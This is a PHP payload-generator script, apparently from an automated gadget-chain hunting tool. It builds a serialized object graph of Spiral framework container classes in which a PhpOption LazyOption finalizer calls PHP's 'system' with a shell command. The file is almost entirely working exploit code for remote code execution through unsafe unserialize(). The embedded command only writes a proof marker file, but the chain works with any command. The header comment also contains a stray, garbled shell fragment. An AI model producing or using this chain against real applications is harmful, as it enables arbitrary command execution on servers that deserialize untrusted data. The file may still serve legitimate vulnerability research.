<?php
/**
 * PHP deserialization-chain payload generator
 * project: spiral  chain: rce-container
 * chain: set -u cd "$(dirname "$0")/../.." OUT=exh/evidence/rce-container.raw CMD=exh/proof/rce-container-command.txt mkdir -p exh/proof exh/evidence
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-container.php > payload.ser
 */

namespace Spiral\Core {
#[\AllowDynamicProperties]
class Container {
    public $state;
    public $resolver;
    public $factory;
    public $container;
    public $binder;
    public $invoker;
    public $scope;
    public $actor;
    public $config;
    public $options;
}

#[\AllowDynamicProperties]
class Options {
    public $checkScope;
    public $validateArguments;
    public $allowSingletonsRebinding;
}

#[\AllowDynamicProperties]
class Config {
    public $scope;
    public $scopedBindings;
    public $actor;
    public $rootLocked;
    public $state;
    public $resolver;
    public $factory;
    public $container;
    public $binder;
    public $invoker;
}
}

namespace Spiral\Core\Internal {
#[\AllowDynamicProperties]
class State {
    public $bindings;
    public $singletons;
    public $injectors;
    public $inflectors;
    public $finalizers;
}

#[\AllowDynamicProperties]
class Resolver {
    public $factory;
    public $container;
}

#[\AllowDynamicProperties]
class Factory {
    public $state;
    public $scope;
    public $actor;
}

#[\AllowDynamicProperties]
class Scope {
    public $parent;
    public $parentScope;
    public $parentActor;
    public $scopeName;
}

#[\AllowDynamicProperties]
class Actor {
    public $state;
    public $binder;
    public $invoker;
    public $container;
    public $resolver;
    public $factory;
    public $scope;
    public $options;
}

#[\AllowDynamicProperties]
class Binder {
    public $state;
    public $container;
    public $scope;
}

#[\AllowDynamicProperties]
class Container {
    public $state;
    public $factory;
    public $scope;
    public $actor;
}

#[\AllowDynamicProperties]
class Invoker {
    public $container;
    public $resolver;
    public $options;
    public $actor;
}
}

namespace PhpOption {
#[\AllowDynamicProperties]
class LazyOption {
    public $callback;
    public $arguments;
    public $option;
}
}

namespace Spiral\Core\Internal\Config {
#[\AllowDynamicProperties]
class StateStorage {
    public $states;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Spiral\\Core\\Container'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Spiral\\Core\\Container\x00state", "\x00Spiral\\Core\\Container\x00resolver", "\x00Spiral\\Core\\Container\x00factory", "\x00Spiral\\Core\\Container\x00container", "\x00Spiral\\Core\\Container\x00binder", "\x00Spiral\\Core\\Container\x00invoker", "\x00Spiral\\Core\\Container\x00scope", "\x00Spiral\\Core\\Container\x00actor", "\x00Spiral\\Core\\Container\x00config", "\x00Spiral\\Core\\Container\x00options"];
$v2 = (new \ReflectionClass('Spiral\\Core\\Internal\\State'))->newInstanceWithoutConstructor();
$v2->__props = ["bindings", "singletons", "injectors", "inflectors", "finalizers"];
setp($v2, "bindings", []);
setp($v2, "singletons", []);
setp($v2, "injectors", []);
setp($v2, "inflectors", []);
$v9 = (new \ReflectionClass('PhpOption\\LazyOption'))->newInstanceWithoutConstructor();
$v9->__props = ["\x00PhpOption\\LazyOption\x00callback", "\x00PhpOption\\LazyOption\x00arguments", "\x00PhpOption\\LazyOption\x00option"];
setp($v9, "callback", "system");
setp($v9, "arguments", [0 => "printf HUNT_RCE_CONTAINER > exh/proof/rce-container-command.txt"]);
setp($v9, "option", null);
setp($v2, "finalizers", [0 => [0 => $v9, 1 => "get"]]);
setp($v1, "state", $v2);
$v15 = (new \ReflectionClass('Spiral\\Core\\Internal\\Resolver'))->newInstanceWithoutConstructor();
$v15->__props = ["\x00Spiral\\Core\\Internal\\Resolver\x00factory", "\x00Spiral\\Core\\Internal\\Resolver\x00container"];
$v16 = (new \ReflectionClass('Spiral\\Core\\Internal\\Factory'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00Spiral\\Core\\Internal\\Factory\x00state", "\x00Spiral\\Core\\Internal\\Factory\x00scope", "\x00Spiral\\Core\\Internal\\Factory\x00actor"];
setp($v16, "state", $v2);
$v18 = (new \ReflectionClass('Spiral\\Core\\Internal\\Scope'))->newInstanceWithoutConstructor();
$v18->__props = ["\x00Spiral\\Core\\Internal\\Scope\x00parent", "\x00Spiral\\Core\\Internal\\Scope\x00parentScope", "\x00Spiral\\Core\\Internal\\Scope\x00parentActor", "\x00Spiral\\Core\\Internal\\Scope\x00scopeName"];
setp($v18, "parent", null);
setp($v18, "parentScope", null);
setp($v18, "parentActor", null);
setp($v18, "scopeName", "root");
setp($v16, "scope", $v18);
$v23 = (new \ReflectionClass('Spiral\\Core\\Internal\\Actor'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00Spiral\\Core\\Internal\\Actor\x00state", "\x00Spiral\\Core\\Internal\\Actor\x00binder", "\x00Spiral\\Core\\Internal\\Actor\x00invoker", "\x00Spiral\\Core\\Internal\\Actor\x00container", "\x00Spiral\\Core\\Internal\\Actor\x00resolver", "\x00Spiral\\Core\\Internal\\Actor\x00factory", "\x00Spiral\\Core\\Internal\\Actor\x00scope", "\x00Spiral\\Core\\Internal\\Actor\x00options"];
setp($v23, "state", $v2);
$v25 = (new \ReflectionClass('Spiral\\Core\\Internal\\Binder'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00*\x00state", "\x00Spiral\\Core\\Internal\\Binder\x00container", "\x00Spiral\\Core\\Internal\\Binder\x00scope"];
setp($v25, "state", $v2);
$v27 = (new \ReflectionClass('Spiral\\Core\\Internal\\Container'))->newInstanceWithoutConstructor();
$v27->__props = ["\x00Spiral\\Core\\Internal\\Container\x00state", "\x00Spiral\\Core\\Internal\\Container\x00factory", "\x00Spiral\\Core\\Internal\\Container\x00scope", "\x00Spiral\\Core\\Internal\\Container\x00actor"];
setp($v27, "state", $v2);
setp($v27, "factory", $v16);
setp($v27, "scope", $v18);
setp($v27, "actor", $v23);
setp($v25, "container", $v27);
setp($v25, "scope", $v18);
setp($v23, "binder", $v25);
$v33 = (new \ReflectionClass('Spiral\\Core\\Internal\\Invoker'))->newInstanceWithoutConstructor();
$v33->__props = ["\x00Spiral\\Core\\Internal\\Invoker\x00container", "\x00Spiral\\Core\\Internal\\Invoker\x00resolver", "\x00Spiral\\Core\\Internal\\Invoker\x00options", "\x00Spiral\\Core\\Internal\\Invoker\x00actor"];
setp($v33, "container", $v27);
setp($v33, "resolver", $v15);
$v36 = (new \ReflectionClass('Spiral\\Core\\Options'))->newInstanceWithoutConstructor();
$v36->__props = ["checkScope", "validateArguments", "allowSingletonsRebinding"];
setp($v36, "checkScope", false);
setp($v36, "validateArguments", true);
setp($v36, "allowSingletonsRebinding", true);
setp($v33, "options", $v36);
setp($v33, "actor", $v23);
setp($v23, "invoker", $v33);
setp($v23, "container", $v27);
setp($v23, "resolver", $v15);
setp($v23, "factory", $v16);
setp($v23, "scope", $v18);
setp($v23, "options", $v36);
setp($v16, "actor", $v23);
setp($v15, "factory", $v16);
setp($v15, "container", $v27);
setp($v1, "resolver", $v15);
setp($v1, "factory", $v16);
setp($v1, "container", $v27);
setp($v1, "binder", $v25);
setp($v1, "invoker", $v33);
setp($v1, "scope", $v18);
setp($v1, "actor", $v23);
$v53 = (new \ReflectionClass('Spiral\\Core\\Config'))->newInstanceWithoutConstructor();
$v53->__props = ["scope", "scopedBindings", "actor", "\x00Spiral\\Core\\Config\x00rootLocked", "state", "resolver", "factory", "container", "binder", "invoker"];
setp($v53, "scope", "Spiral\\Core\\Internal\\Scope");
$v55 = (new \ReflectionClass('Spiral\\Core\\Internal\\Config\\StateStorage'))->newInstanceWithoutConstructor();
$v55->__props = ["\x00Spiral\\Core\\Internal\\Config\\StateStorage\x00states"];
$v56 = [];
$v56["root"] = $v2;
setp($v55, "states", $v56);
setp($v53, "scopedBindings", $v55);
setp($v53, "actor", "Spiral\\Core\\Internal\\Actor");
setp($v53, "rootLocked", false);
setp($v53, "state", "Spiral\\Core\\Internal\\State");
setp($v53, "resolver", "Spiral\\Core\\Internal\\Resolver");
setp($v53, "factory", "Spiral\\Core\\Internal\\Factory");
setp($v53, "container", "Spiral\\Core\\Internal\\Container");
setp($v53, "binder", "Spiral\\Core\\Internal\\Binder");
setp($v53, "invoker", "Spiral\\Core\\Internal\\Invoker");
setp($v1, "config", $v53);
setp($v1, "options", $v36);

echo hunt_ws($v1);
}
